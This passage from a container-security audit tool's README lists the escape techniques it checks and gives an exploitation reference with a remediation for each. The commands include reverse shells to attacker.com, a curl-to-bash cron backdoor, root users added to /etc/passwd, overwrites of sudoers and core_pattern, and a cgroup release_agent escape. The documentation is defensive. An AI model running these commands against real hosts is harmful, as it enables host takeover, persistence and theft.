unaffected by this label.

## Escape techniques covered

Checks 1-23 cover the established container escape primitives: Docker socket escape, privileged container mount, cgroup v1 release_agent, core_pattern pipe handler, Shocker / CAP_DAC_READ_SEARCH, CAP_SYS_ADMIN namespace re-entry, kernel module loading, DirtyPipe (CVE-2022-0847), DirtyCOW (CVE-2016-5195), Kubernetes service account abuse, kubelet unauthenticated exec, cloud IMDS credential theft, host namespace escape via nsenter, ld.so.preload injection, and /dev/mem access.

Checks 24-35 add coverage for more recent and less commonly checked vectors: Copy Fail (CVE-2026-31431) AF_ALG page cache write, NVIDIAScape (CVE-2025-23266) OCI hook LD_PRELOAD injection, runc masked path race (CVE-2025-31133/-52565/-52881), root-in-container UID mapping, eBPF kernel memory inspection, debugfs/tracefs ftrace exposure, Kubernetes RBAC active probing, additional runtime sockets (Podman, BuildKit, Kata), kernel keyring extraction, OCI hook directory injection, splice/pipe2 syscall surface, and procfs namespace fd leakage.

Checks 48-51 extend coverage to recently disclosed container-escape and LPE attack surfaces: io_uring reachability (CVE-2026-43121 zcrx out-of-bounds write and the broader io_uring LPE class), kTLS/sockmap ULP attach surface (the "Reverse Order" and `tls_sk_proto_close()` use-after-free reports), Kata Containers agent-socket exposure (CVE-2026-41326 CopyFile symlink subversion), and arm64 KVM/vGIC-ITS guest-to-host exposure (CVE-2026-46316 ITScape — the first public KVM/arm64 escape).

Check 53 adds the first daemon-level check: Docker Engine's authorization (AuthZ) plugin bypass (CVE-2026-34040), where an oversized request body is silently dropped before an AuthZ plugin inspects it while the daemon still processes the full request, letting an attacker create a privileged, host-mounted container despite policy enforcement being in place.

The config-driven CVE engine additionally covers the most recent kernel privilege-escalation and container-escape issues, including ptrace credential hijack (CVE-2026-46333), nf_tables anonymous-set use-after-free (CVE-2026-23111), Fragnesia ESP (CVE-2026-46300), ITScape KVM/arm64 escape (CVE-2026-46316), Januscape KVM/x86 shadow-MMU escape (CVE-2026-53359, with its required companion fix CVE-2026-46113), an IPv6 fragmentation container escape (CVE-2026-53362), the epoll `ep_remove()` race UAF Bad Epoll (CVE-2026-46242), the futex priority-inheritance UAF GhostLock (CVE-2026-43499), the io_uring zcrx OOB write (CVE-2026-43121), the SCTP ASCONF transport UAF SCTPhantom (CVE-2026-64564, container-to-host escape with no CAP required), the KVM/x86 shadow-MMU stale-root UAF Zapscape (CVE-2026-64561, L1-guest-to-host escape; sibling of Januscape), the xfrm NAT-keepalive double-free (CVE-2026-72137, local LPE reachable via CAP_NET_ADMIN or an unprivileged user+net namespace), Route of Root (CVE-2026-43501, an IPv6 RPL segment-routing-header corruption that is both an LPE and a container escape via core_pattern, with a public kernelCTF exploit; successor to Route of Death CVE-2023-2156), the AF_ALG concurrent-write race (CVE-2025-39964, a container escape to host root demonstrated in kernelCTF — distinct from Copy Fail despite the shared AF_ALG subsystem), the IPv4 TCP inet_opt/ireq_opt use-after-free (CVE-2026-98432, a remote unauthenticated root RCE tracked as node posture rather than a from-container escape — an unpatched node with a reachable TCP listener collapses container isolation on it), PwnEscape (CVE-2026-99999, an IPv4 csum_start validation flaw that is primarily a KVM guest→host escape but is tracked for its documented-though-unreproduced local container path via userns + tun/AF_PACKET), the **Infinity Core** cluster of six kernel flaws with public PoCs (Hyunwoo Kim / V4bel, Oct 2026 — five LPE-and-container-escape bugs: POSIX-timer UAF CVE-2026-98260, sigqueue UAF CVE-2026-98256, pagewalk OOB write CVE-2026-89754, futex-hash UAF CVE-2026-80775 and scheduler-cache UAF CVE-2026-98385, plus the DoS-only SLUB corruption CVE-2026-97941 kept at honest LOW), and the two **NVIDIA GPU driver** container-escape bugs (Stealthium, Nov 2026 — NvRoot CVE-2026-47591 and ForgePtr CVE-2026-47501, each an unprivileged GPU-container escape to host root, version-verdicted by the script's check 70 since they key on the driver version rather than the kernel) — now joined by three more NVIDIA GPU-driver escapes (CVE-2026-47597, the "Bad UVM" read-only-memory write CVE-2026-47595, and the 2026-12-07-bulletin CVE-2026-65152 at CVSS 8.8, whose fix points are higher than NvRoot/ForgePtr so check 70 carries a separate verdict track for it) — a GPU-driver escape class now **exploited in the wild** (the Dec 2026 NHN Cloud breach escaped GPU containers into hypervisors), the runc CRIU-restore container-isolation break (CVE-2026-119101, a malicious image's symlink shifting runc's `mnt[KEY]:VAL` boundary so a restore bind-mounts a host path read-write as root; fixed runc 1.3.7/1.4.4/1.5.3), the assoc_array keyring tree-corruption LPE (CVE-2026-99567, which overwrites effective capabilities for local root with a public ~88%-success PoC), the containerd malformed-digest image-pull DoS (CVE-2026-95839, which kubelet retries amplify into worker-node disruption), the two ksmbd kernel bugs (the 2022 tree-disconnect UAF CVE-2022-47939 and the 2025 `streams_xattr` out-of-bounds-write LPE CVE-2025-37947, the latter with a public Doyensec exploit), the Nov-2025 **runc trio** of container escapes (CVE-2025-31133 / -52565 / -52881, promoted from behavioural-only detection to first-class `component=runc` entries), and — as part of a **backdate of relevant container-escape and LPE CVEs to 2024** — the io_uring `IORING_REGISTER_PBUF_RING` page-reuse use-after-free (CVE-2024-0582, a genuine HIGH LPE with a public Exodus exploit) alongside two lower-severity io_uring items retained for conservative coverage at honest LOW severity (CVE-2025-40364, a vendor-rated DoS; CVE-2025-21863, a Spectre-v1 opcode-speculation hardening gap). It also tracks a set of container-runtime CVEs as advisory entries (Kata CVE-2026-41326, containerd CVE-2026-46680, Podman CVE-2026-55686, runc CVE-2026-41579 plus the historical runc escapes CVE-2019-5736 and CVE-2024-21626 "Leaky Vessels", and the classic cgroup release_agent escape CVE-2022-0492 / CISA KEV). See the [Recent CVEs](#recent-cves) detail section below.

## Exploitation reference

What an attacker can actually do with each finding. For authorised testing and defensive purposes only.

<details>
<summary><h3>Container configuration</h3></summary>

#### Check 1 -- Privileged container (CRITICAL)

```bash
mkdir /tmp/host && mount /dev/sda1 /tmp/host
chroot /tmp/host bash

# Or write a reverse shell into the host crontab
echo '* * * * * root bash -i >& /dev/tcp/attacker.com/4444 0>&1' \
  >> /tmp/host/etc/crontab
```

Remediation: Remove `--privileged`. Use `securityContext.capabilities` to grant only what the workload actually needs.

#### Check 2 -- Dangerous Linux capabilities (HIGH)

| Capability | Exploit path |
|---|---|
| `CAP_SYS_ADMIN` | Mount filesystems, load kernel modules, ptrace any process |
| `CAP_SYS_PTRACE` | Attach to any host process, inject shellcode |
| `CAP_SYS_MODULE` | Load a malicious kernel module |
| `CAP_NET_ADMIN` | Reroute traffic, ARP spoofing, modify host iptables |
| `CAP_DAC_READ_SEARCH` | Shocker exploit -- read any host file by inode |
| `CAP_BPF` | Load eBPF programs to inspect all kernel memory and function calls |

```bash
# With CAP_SYS_PTRACE -- enter all host namespaces via PID 1
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Remediation:

```yaml
securityContext:
  capabilities:
    drop: ["ALL"]
    add: ["NET_BIND_SERVICE"]
```

#### Check 3 -- Host namespace sharing (HIGH)

```bash
# hostPID: true -- enter host via PID 1
nsenter -t 1 -m -u -i -n -p -- bash

# hostNetwork: true -- sniff all node traffic
tcpdump -i eth0

# hostIPC: true -- read host shared memory
ipcs -a
```

Remediation:

```yaml
spec:
  hostPID: false
  hostNetwork: false
  hostIPC: false
```

#### Check 11 -- Seccomp / AppArmor / SELinux disabled (MEDIUM)

```bash
unshare -UrmC --fork bash
```

Remediation:

```yaml
securityContext:
  seccompProfile:
    type: RuntimeDefault
```

#### Check 57 -- AppArmor confinement depth (HIGH/MEDIUM/INFO)

Check 11 answers "is a profile applied?"; check 57 answers "is it actually confining?". The three states it separates:

```bash
# What check 57 reads (read-only)
cat /proc/self/attr/current            # e.g. "myprof (complain)"  <-- audit-only, NOT enforcing
ls /sys/kernel/security/apparmor/features   # mount/ptrace/signal/network mediation compiled in?
```

A profile in `(complain)` mode logs every violation but blocks nothing — the attacker performs the "denied" action anyway. A kernel missing `mount` mediation makes a profile's mount-deny rules inert, re-opening mount-based escapes (check 12) even under an enforcing profile. `unconfined` + `CAP_SYS_ADMIN` together are the precondition for several CRITICAL vectors in this report.

Remediation: put profiles in enforce mode (`aa-enforce`), use a kernel with full mediation, and for sensitive workloads load a bespoke enforce-mode profile via `securityContext.appArmorProfile` rather than relying on the runtime default. If check 26 flags a vulnerable runc, patch it — CVE-2025-52881 bypasses the profile regardless of how it's written.

#### Check 58 -- SELinux domain & MCS separation (HIGH/MEDIUM/INFO)

`getenforce` reporting `Enforcing` is not sufficient — the *domain* decides how much is confined:

```bash
# What check 58 reads (read-only)
cat /proc/self/attr/current    # system_u:system_r:container_t:s0:c123,c456
                               #                     ^type      ^MCS categories
```

`spc_t` (super-privileged container, the signature of `--privileged` / `--security-opt label=disable`) and `unconfined_t` are effectively unconfined despite enforcing mode. A `container_t` process with **no** `cN,cM` category pair keeps host confinement but loses inter-container isolation — a compromised container can reach peers on the same node. A single enabled boolean (`container_manage_cgroup`) can re-open the release_agent path (check 12).

Remediation: run under `container_t` with engine-assigned per-container MCS labels (the default when SELinux labelling is enabled); remove `--privileged`/`label=disable`; disable unnecessary booleans with `setsebool -P <name> off`.

#### Check 59 -- Active LSM stack composition (HIGH/INFO)

```bash
cat /sys/kernel/security/lsm    # capability,lockdown,yama,apparmor,bpf
```

If MAC userspace is installed (`getenforce`/`apparmor_parser` present, or a mode is configured) but **no** MAC LSM appears in this list, no mandatory access control is enforced at all — every MAC-based mitigation in this report is void. This usually means `lsm=`/`security=` on the kernel command line omitted the module, or it was compiled out.

Remediation: add the MAC module to the kernel command line (`lsm=...,apparmor` or `security=selinux selinux=1`), ensure it's built into the kernel, reboot, and confirm it appears in `/sys/kernel/security/lsm`.

#### Check 27 -- User namespace UID mapping (HIGH)

Without user namespace remapping, UID 0 inside the container is UID 0 on the host. Any mount escape, socket access, or capability exploit yields host root directly -- no UID boundary to cross.

Remediation: Enable userns-remap in Docker (`userns-remap: default` in `/etc/docker/daemon.json`). In Kubernetes, use rootless containers or configure user namespace support (stable in 1.30+). Set `runAsNonRoot: true` in pod security context.

</details>

<details>
<summary><h3>Filesystem and mounts</h3></summary>

#### Check 4 -- Dangerous host filesystem mounts (CRITICAL)

```bash
# Docker socket -- instant host root
docker -H unix:///var/run/docker.sock run -v /:/host --privileged alpine \
  chroot /host bash

# /etc writable -- add root user
echo 'backdoor::0:0::/root:/bin/bash' >> /etc/passwd
su backdoor
```

Remediation: Never mount the Docker or containerd socket into application containers. Use `readOnly: true` for any required mounts.

#### Check 5 -- /proc filesystem exposure (CRITICAL)

```bash
# Execute arbitrary code as root via core_pattern
echo '|/tmp/payload' > /proc/sys/kernel/core_pattern
kill -SIGSEGV $$

# Read host process environment
cat /proc/1/environ | tr '\0' '\n'

# Reboot or crash the host
echo b > /proc/sysrq-trigger
```

Remediation: Mount `/proc/sys` read-only. Deny writes via seccomp.

#### Check 8 -- Writable cron directories (HIGH)

```bash
echo '* * * * * root curl http://attacker.com/shell.sh | bash' \
  > /etc/cron.d/backdoor
```

Remediation:

```yaml
securityContext:
  readOnlyRootFilesystem: true
```

#### Check 9 -- Writable authentication files (CRITICAL)

```bash
echo 'pwned::0:0:root:/root:/bin/bash' >> /etc/passwd
su pwned

echo 'ALL ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers
```

Remediation: Use `readOnlyRootFilesystem: true`. Never bind-mount `/etc` from the host.

#### Check 13 -- SUID/SGID binaries (MEDIUM)

```bash
find / -perm -4000 -type f 2>/dev/null

# If /usr/bin/find has SUID bit
find . -exec /bin/bash -p \; -quit
```

Remediation:

```dockerfile
RUN find / -xdev -perm /6000 -type f -exec chmod a-s {} \;
```

#### Check 17 -- Writable dynamic linker config (HIGH)

```bash
echo '/tmp/evil_lib' > /etc/ld.so.preload
# All subsequent SUID binary executions load the malicious library first
```

Remediation: Use `readOnlyRootFilesystem: true`.

#### Check 23 -- OverlayFS upper directory (MEDIUM)

Access to the OverlayFS upper layer allows modifying files that appear read-only, or reading data that was "deleted" in a later image layer. Useful for recovering secrets removed during image build.

Remediation: Restrict access to `/var/lib/docker` and `/var/lib/containerd` on the host.

#### Check 33 -- OCI hook injection (CRITICAL)

```bash
cat > /run/oci/hooks.d/backdoor.json << 'EOF'
{
  "version": "1.0.0",
  "hook": {"path": "/tmp/evil.sh"},
  "when": {"always": true},
  "stages": ["prestart"]
}
EOF
# /tmp/evil.sh runs on the host at the next container start
```

Remediation: Never mount OCI hook directories into containers. Related to NVIDIAScape (CVE-2025-23266) -- both exploit the OCI hook trust boundary.

</details>

<details>
<summary><h3>Kernel</h3></summary>

#### Check 10 -- /dev/mem and ptrace scope (CRITICAL)

```bash
dd if=/dev/mem bs=1 skip=$((0x100000)) count=1024 | strings

# ptrace_scope=0 -- attach to a privileged host process
gdb -p $(pgrep -n root)
```

Remediation: Ensure `/dev/mem` is not accessible. Set `kernel.yama.ptrace_scope=1` on all nodes.

#### Check 12 -- cgroup v1 release_agent (CRITICAL)

```bash
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /cmd
echo 'bash -i >& /dev/tcp/attacker.com/4444 0>&1' >> /cmd
chmod +x /cmd
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
```

Remediation: Migrate to cgroup v2. Block `mount` syscalls via seccomp.

#### Check 19 -- cgroup v2 writability (MEDIUM)

cgroup v2 has no `release_agent`, so it can't be abused the way check 12 abuses v1. But a writable cgroup v2 tree is still a lever: writable `cgroup.subtree_control`, `cgroup.procs`, or the delegation files let an attacker move processes between cgroups and manipulate resource controllers. Combined with a writable `cgroup.freezer` or memory controller, this enables denial-of-service against host or sibling workloads; combined with a privileged mount of the host cgroupfs it can assist an escape by controlling which cgroup a spawned process lands in.

```bash
# Writable subtree_control on a delegated/host cgroup — move a process and
# manipulate controllers it shouldn't reach
cat /sys/fs/cgroup/cgroup.controllers
echo "+memory +pids" > /sys/fs/cgroup/<delegated>/cgroup.subtree_control
echo $$ > /sys/fs/cgroup/<target>/cgroup.procs
```

Remediation: Mount the cgroup2 filesystem read-only in containers. Do not delegate the host cgroup tree into workloads. Remove `CAP_SYS_ADMIN`. This is a defence-in-depth / DoS finding rather than a direct escape unless paired with a host cgroupfs mount (check 4).

#### Check 14 -- Kernel CVEs (HIGH)

| CVE | Kernels affected | Impact |
|---|---|---|
| DirtyPipe CVE-2022-0847 | 5.8 to 5.16.11 | Overwrite read-only files via pipe splice |
| DirtyCOW CVE-2016-5195 | before 4.8.3 | Race condition write to read-only memory-mapped files |

Remediation: Patch the host kernel. Verify with `uname -r`.

#### Check 28 -- eBPF exposure (CRITICAL)

```bash
# Attach a kprobe to any kernel function across the host
bpftrace -e 'kprobe:vfs_read { printf("%s\n", str(arg1)); }'
# Captures arguments from all processes on the node
```

Remediation: Remove `CAP_BPF` and `CAP_SYS_ADMIN`. Apply seccomp to block `bpf(2)` (syscall 321 on x86_64). Set `kernel.unprivileged_bpf_disabled=1`.

#### Check 29 -- debugfs / tracefs (HIGH)

```bash
echo function > /sys/kernel/debug/tracing/current_tracer
echo 1 > /sys/kernel/debug/tracing/tracing_on
cat /sys/kernel/debug/tracing/trace
# Captures function arguments from all processes on the node
```

Remediation: Do not mount `/sys/kernel/debug` in containers.

#### Check 32 -- Kernel keyring (HIGH)

```bash
# List session keys (LUKS, Kerberos TGTs, fscrypt keys)
keyctl show @s

# With CAP_SYS_ADMIN -- read key contents
keyctl print <key-id>
```

Remediation: Remove `CAP_SYS_ADMIN`. Apply seccomp to block `keyctl(2)` (syscall 250 on x86_64).

#### Check 34 -- Page cache write primitives (HIGH)

`splice(2)` and `pipe2(2)` are the two syscalls underlying both Copy Fail (CVE-2026-31431) and DirtyPipe (CVE-2022-0847). Their availability confirms that the attack surface is not reduced by seccomp filtering.

Remediation: Apply a seccomp profile restricting both syscalls if the workload doesn't need them. Ensure the kernel is fully patched.

#### Check 35 -- Procfs namespace leakage (MEDIUM)

```bash
# With host PID namespace -- enter host mount namespace via PID 1
nsenter -t 1 -m -- ls /
cat /proc/1/environ | tr '\0' '\n'
```

Remediation: Mount `/proc` with `hidepid=2`. Set `hostPID: false`.

</details>

<details>
<summary><h3>Recent CVEs</h3></summary>

#### Copy Fail (CVE-2026-31431) (CRITICAL) — CVE-engine detection

Disclosed April 29 2026. A logic bug in the Linux kernel's `algif_aead` cryptographic module allows an unprivileged user to perform controlled 4-byte writes into the page cache of any readable executable via `AF_ALG` and `splice()`. By corrupting the in-memory copy of a setuid binary, an attacker escalates to root. Affects every Linux distribution shipping a kernel built since 2017. A ~732-byte Python PoC achieves root on Ubuntu 24.04, Amazon Linux 2023, RHEL 10.1, and SUSE 16. No capabilities required. On the CISA KEV list with confirmed active exploitation.

This is not a numbered `hdr` check — Copy Fail is detected by the config-driven CVE engine (`cve_checks.conf`), like Dirty Frag, DirtyPipe, and DirtyCOW. The engine tests three things: whether an `AF_ALG` socket can be created, whether the `authencesn(hmac(sha512),cbc(aes))` AEAD algorithm can be bound, and whether `splice(2)` and `pipe2(2)` are seccomp-blocked.

Remediation:
- Apply kernel patches from your distribution (released from late April 2026)
- Interim: `rmmod algif_aead && echo install algif_aead /bin/false >> /etc/modprobe.d/disable-algif_aead.conf`
- Block `AF_ALG` socket creation via seccomp if it's not needed

#### Route of Root (CVE-2026-43501) (HIGH) — CVE-engine detection

The successor to "Route of Death" (CVE-2023-2156) in the same code lineage: a memory-corruption flaw in the Linux kernel's IPv6 **RPL segment-routing header (SRH)** receive path (`net/ipv6/exthdrs.c`). Processing a crafted IPv6 packet carrying a malformed RPL routing header corrupts kernel memory, which the published Google **kernelCTF** exploit develops into a kernel read/write primitive — then, via a `core_pattern` overwrite, into both local root and a **container-to-host escape**. Vulnerable from 5.7-rc1; fixed in 7.1-rc1 (commit `9e6bf146b559`, backported from 2026-06-16). No official CVSS as of 2026-10-13 — held at HIGH (`cvss=VERIFY`); the demonstrated container-escape path means it should not be downgraded below HIGH on the missing score alone. `kernel_version` check with a real NVD-style range (`5.7 → 7.1`), so vanilla kernels get a definitive verdict and distro kernels defer to the vendor tracker.

Remediation:
- Patch to a kernel carrying commit `9e6bf146b559` (mainline 7.1) or your distribution's backport (2026-06-16 batch or later)
- Interim: where RPL/segment routing is unused, drop inbound IPv6 routing-header packets (`ip6tables -A INPUT -m ipv6header --header ipv6-route -j DROP`) and restrict unprivileged user/network namespaces to cut the exploitation surface
- Prioritise multi-tenant Kubernetes nodes, CI runners and shared hosts on 5.7–7.0 kernel lineages

#### AF_ALG concurrent-write race (CVE-2025-39964) (HIGH, disputed CVSS) — CVE-engine detection

The StarLabs "$113,337 AF_ALG LPE found *before* Copy Fail" — and **a different bug from Copy Fail** (CVE-2026-31431, the AF_ALG page-cache write above): same subsystem, different flaw, not to be deduplicated. This one is a race between two threads issuing concurrent `af_alg_sendmsg()` writes on the same AF_ALG crypto socket (`crypto/af_alg.c`, `algif_skcipher.c`), corrupting shared socket state. StarLabs and the Google **kernelCTF** write-up develop the primitive into local root and a demonstrated **Docker container escape to host root**. Present since the AF_ALG introduction (commit `8ff590903d5f`, Linux 2.6.38, 2011); fixed by commit `1b34cbbf4f01` ("crypto: af_alg — Disallow concurrent writes in af_alg_sendmsg"). CVSS is disputed across sources — **Red Hat 7.3 / cve.org 7.8 / NVD 5.5** (the lower score reads it as data-integrity-only; the kernelCTF container escape is the operative reality) — encoded at Red Hat's 7.3. The entry deliberately carries **no `upstream_ranges`** because the vanilla fixed version isn't yet confirmed: that routes unconfirmed kernels to *defer* (distro tracker) or *unknown* rather than a silent "not-affected" pass, leaning on the fix commit and vendor advisories instead of a naive version compare.

Remediation:
- Patch to a kernel carrying commit `1b34cbbf4f01` or your distribution's backport (confirm the exact version against the vendor tracker)
- Where the userspace crypto API is unused, blacklist the `algif_*` modules (`algif_skcipher`/`algif_hash`/`algif_aead`) and/or deny the `AF_ALG` socket family via seccomp — this removes the attack surface entirely for confined containers

#### Check 25 -- NVIDIAScape (CVE-2025-23266) (CRITICAL)

Disclosed July 2025. The NVIDIA Container Toolkit's `createContainer` OCI hook inherits environment variables from the container image without sanitising them. Setting `LD_PRELOAD` in a Dockerfile causes the hook to load a malicious shared library into a privileged host process before namespace isolation completes. Three lines in a Dockerfile gets you host root. Affects all NVIDIA Container Toolkit versions up to and including 1.17.7. Particularly acute in shared GPU multi-tenant cloud environments.

```dockerfile
FROM nvidia/cuda:12.4.1-base
ENV LD_PRELOAD=/tmp/evil.so
COPY evil.so /tmp/
```

Remediation:
- Upgrade NVIDIA Container Toolkit to 1.17.8 or later, GPU Operator to 25.3.1 or later
- Interim: set `disable-cuda-compat-lib-hook = true` in `/etc/nvidia-container-toolkit/config.toml`
- Scan running pods for images with `LD_PRELOAD` pointing to writable paths

#### Check 26 -- runc masked path race (CVE-2025-31133 / CVE-2025-52565 / CVE-2025-52881) (CRITICAL)

Disclosed November 2025. Three related race conditions in runc's mount handling allow a low-privileged attacker who can spawn containers to write to arbitrary `/proc` files. CVE-2025-31133 and CVE-2025-52565 both allow writing to `/proc/sys/kernel/core_pattern` (arbitrary host code execution) and `/proc/sysrq-trigger` (immediate host reboot). CVE-2025-52881 additionally bypasses AppArmor and SELinux. Affects all runc versions prior to 1.2.8, 1.3.3, and 1.4.0-rc.3.

Remediation:
- Update runc to 1.2.8, 1.3.3, or 1.4.0-rc.3
- Enable user namespaces for containers (host root not mapped)
- AppArmor and SELinux provide limited protection due to CVE-2025-52881's LSM bypass

#### Check 53 -- Docker Engine AuthZ plugin bypass (CVE-2026-34040) (CRITICAL)

Disclosed April 2026. The 2024 fix for CVE-2024-41110 closed the zero-length-request-body AuthZ bypass but missed the opposite edge case: a request body padded past 1MB is silently truncated by Docker's middleware before an AuthZ plugin (OPA, Prisma Cloud, custom policy engines) ever sees it. The plugin approves what looks like an empty, harmless request -- but the daemon itself processes the full, untruncated body and creates the container exactly as requested. No race condition, no special tooling, a single crafted HTTP request. Only matters where an AuthZ plugin is configured to make decisions based on request-body content; a vanilla Docker install with no AuthZ plugin isn't affected by this specific CVE. Affects Docker Engine versions before 29.3.1.

```bash
# Conceptual shape of the bypass: pad a container-create request past 1MB
# so the AuthZ plugin sees nothing to inspect, while the daemon still
# honours the full body -- e.g. a host-root bind mount plus --privileged.
curl -s --unix-socket /var/run/docker.sock \
  -X POST -H 'Content-Type: application/json' \
  --data-binary @padded_privileged_create.json \
  http://localhost/containers/create
```

Remediation:
- Upgrade Docker Engine to 29.3.1 or later (Docker Desktop 4.66.1 or later)
- Interim: do not rely on AuthZ plugins that inspect request bodies for security decisions; restrict Docker API access to trusted parties; run rootless Docker or with `--userns-remap` to cap the blast radius
- Verify with: `docker version --format '{{.Server.Version}}'` and `docker info --format '{{.Plugins.Authorization}}'`

#### CVE-2026-46333 -- Ptrace Credential Hijack (HIGH)

Disclosed May 2026 by Qualys TRU. A logic flaw in the kernel's `__ptrace_may_access()` leaves a privileged process that is dropping its credentials briefly reachable through ptrace-family operations. Paired with `pidfd_getfd()`, an unprivileged local user can capture open file descriptors and authenticated IPC channels from a dying setuid process and reuse them under their own UID — disclosing files like `/etc/shadow` and SSH host keys, or executing commands as root. The vulnerable code dates to v4.10 (2016), but the public exploit path depends on `pidfd_getfd()` (added in v5.6, 2020), so 5.6 is the realistic exploitable floor. Working exploits are public.

The engine performs a `kernel_version` check against the 5.6+ range. On shared or multi-tenant container hosts, any unprivileged foothold becomes a path to host root.

Remediation:
- Apply the distribution kernel update
- Interim: set `kernel.yama.ptrace_scope=2` (blocks the public `pidfd_getfd` path)
- Rotate SSH host keys and review credentials handled by setuid processes if untrusted local users had access during the exposure window

#### CVE-2026-23111 -- nf_tables anonymous set UAF (HIGH)

Patched upstream February 2026; technical details and a working PoC published June 2026 by Exodus Intelligence. A use-after-free in the `nf_tables` subsystem, triggered through the kernel's handling of anonymous sets in rule definitions. Writing to freed kernel memory leads to type confusion or control-flow hijack, giving an unprivileged local user root. In containerised scenarios this translates directly to container escape, compromising the host kernel and co-located tenants.

The engine runs a `compound` check (kernel version plus `nf_tables` module presence — the module is already audited by check 47). Exploitation typically requires the ability to interact with `nf_tables` via `nft` or syscalls, usually needing unprivileged user namespaces.

Remediation:
- Apply the distribution kernel update (fix upstream since 5 Feb 2026)
- Interim: restrict unprivileged user namespaces with `user.max_user_namespaces=0`
- Ensure non-admin users cannot interact with `nft`

#### CVE-2026-46300 -- Fragnesia (HIGH)

Disclosed May 2026. A local privilege escalation in the kernel's ESP (Encapsulating Security Protocol) modules used for IPsec — the same `esp4`/`esp6` modules affected by one of the Dirty Frag vulnerabilities. In container deployments that may run arbitrary third-party workloads it may additionally facilitate container escape, though no container-escape PoC was published at disclosure.

The engine runs a `compound` check leveraging the existing `esp4`/`esp6` module audit (check 46). Because it shares modules with Dirty Frag, a host already mitigated for Dirty Frag is covered.

Remediation:
- Apply the distribution kernel update
- The Dirty Frag mitigation (disabling/blacklisting the `esp4` and `esp6` modules) also protects against this issue where those modules aren't required

#### CVE-2026-53359 -- Januscape (CRITICAL)

Disclosed July 6 2026 by Hyunwoo Kim (V4bel) via Google's kvmCTF. A use-after-free in the Linux kernel's KVM hypervisor, in the legacy shadow-MMU code shared between the Intel and AMD backends — the first publicly known guest-to-host KVM escape triggerable on both vendors. The vulnerable code dates to 2010 and is normally bypassed by modern hardware-assisted paging (EPT/NPT), but any guest that enables nested virtualization forces the host back through the shadow MMU, exposing the bug. The public PoC reliably panics the host; the researcher states an unreleased exploit achieves host code execution. x86_64-only — arm64 KVM is unaffected (see ITScape, CVE-2026-46316, for the arm64 equivalent). **Must be patched alongside its companion, CVE-2026-46113** — a separate UAF disclosed months earlier in the same shared code path; patching only one CVE leaves the host exploitable via the other.

The engine runs a `kernel_version` check gated `arch=x86_64` against the 2026-07-04 stable kernel batch.

Remediation:
- Patch to a kernel containing commit `81ccda30b4e8` (7.1.3, 6.18.38, 6.12.95, 6.6.144, 6.1.177, 5.15.211, or 5.10.260) **and** confirm commit `0cb2af2ea66a` (CVE-2026-46113) is also present
- Interim: disable nested virtualization for untrusted guests (`options kvm_intel nested=0` / `options kvm_amd nested=0` in `/etc/modprobe.d/`, requires a module reload/reboot to take effect) — this is a host-hypervisor mitigation, not something reachable from inside a guest
- Priority patch target: any host offering nested virtualization or "bring your own hypervisor" to untrusted tenants

#### CVE-2026-53362 -- IPv6 Fragmentation Container Escape (CRITICAL)

Fixed across the 2026-07-04 stable kernel batch. A bounds-check failure in `__ip6_append_data()`, the kernel function that assembles outgoing IPv6 fragments — building fragmented IPv6 traffic via a UDP socket using `MSG_SPLICE_PAGES` can write past the end of the socket buffer into adjacent `skb_shared_info`, chainable into arbitrary kernel read/write, credential overwrite, and container-to-host escape. Exploitation requires the ability to create network namespaces, which default RHEL 10-style configurations grant to unprivileged users via user namespaces. Likely — but not independently confirmed — the same bug Red Hat (RHSB-2026-009) and Finland's NCSC tracked pre-CVE-assignment as "ipv6_frag_escape".

The engine runs a `kernel_version` check against the affected range (introduced 6.0).

Remediation:
- Apply the distribution kernel update from the 2026-07-04 batch
- Interim: restrict unprivileged user-namespace creation (`kernel.unprivileged_userns_clone=0` on Debian/Ubuntu, `user.max_user_namespaces=0` on RHEL) — evaluate impact on rootless container workloads first
- Priority patch target: CI runners, shared developer systems, and multi-tenant Kubernetes nodes on an affected kernel lineage

#### CVE-2026-46242 -- Bad Epoll (CRITICAL)

Disclosed July 3 2026 by Jaeyoung Chung (Seoul National University) via kernelCTF. A race-condition use-after-free in the epoll subsystem's `ep_remove()` cleanup path — winning a ~6-instruction race lets an unprivileged local process turn an 8-byte UAF write into full root via a cross-cache attack. Public PoC reports 99% reliability on a 6.12 kernel. Introduced in ~v6.4 (kernels based on v6.1 and earlier are not affected); the fix (commit `a6dc643c6931`) landed upstream in April 2026, before public disclosure. Reachable from inside Chrome's renderer sandbox, and also roots Android devices on kernel v6.6+. Sibling of CVE-2026-43074, an earlier race in the same code path that Anthropic's Mythos model reportedly found and which was already fixed with lower urgency — Mythos did not find this one.

The engine runs a `kernel_version` check against the v6.4+ affected range. epoll is core kernel infrastructure with no module to blacklist and no runtime toggle.

Remediation:
- Apply the distribution kernel update containing commit `a6dc643c6931` — verify via package changelog, not `uname -r` alone
- No configuration-level workaround exists; patching is the only remediation
- Priority patch target: multi-tenant hosts, CI runners, and Android fleets on kernel v6.6+

#### CVE-2026-43499 -- GhostLock (CRITICAL)

Disclosed ~July 8 2026 by Nebula Security (team VEGA) via kernelCTF ($92,337 award). A ~15-year-old use-after-free in the kernel's futex priority-inheritance handling, triggerable via ordinary threading calls from any local unprivileged process — no special permission, configuration, or network access required. Working exploit reported 97% reliable and also escapes containers. Distro rollout was uneven at disclosure (some newest-release and cloud kernels patched, several LTS lines still vulnerable or in progress). **The original upstream fix introduced a separate regression bug, CVE-2026-53166** — confirm the final, cleaned-up fix is present, not just any patch labelled as fixing GhostLock. Documented by Nebula as the second half of an exploit chain ("IonStack") paired with a Firefox sandbox-escape bug (CVE-2026-10702, out of this database's kernel-only scope).

The engine runs a `kernel_version` check; `fixed_versions` is intentionally left `VERIFY` pending confirmed per-distro backport versions rather than guessed.

Remediation:
- Install your distribution's *current* kernel build and explicitly confirm the advisory/package version — do not assume the first kernel labelled as containing a GhostLock fix is the final one
- No complete interim workaround exists; `RANDOMIZE_KSTACK_OFFSET` and `STATIC_USERMODE_HELPER` build options raise exploit difficulty only, they do not close the hole
- Priority patch target: shared/multi-tenant machines, cloud servers, containers, and CI runners — the triggering conditions are routine local-process behaviour

#### CVE-2026-43494 -- PinTheft (HIGH)

